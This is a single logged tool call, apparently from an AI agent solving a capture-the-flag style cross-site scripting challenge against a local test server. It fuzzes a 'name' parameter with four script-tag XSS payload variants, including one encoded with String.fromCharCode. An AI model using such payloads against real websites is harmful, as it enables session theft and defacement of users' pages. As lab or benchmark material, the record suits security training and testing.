# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"批量测试 4 种 payload 变体，找 alert 消息恰为 'XSS' 的可执行注入","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"max-requests":4,"query":{"name":"{{params(payload)}}"},"regexp-match":"solution-text|Fail|Congrat|flag|Error|alert","url":"http://127.0.0.1:32848/page","variables":{"payload":["\u003cscript\u003ealert(\"XSS\")\u003c/script\u003e","\u003cscript\u003ealert( String.fromCharCode(88,83,83) )\u003c/script\u003e","\u003cscript\u003ewindow.onload=()=\u003ealert('XSS')\u003c/script\u003e","\u003cscript\u003econfirm('XSS')\u003c/script\u003e"]}},"identifier":"xss_variants"}
```

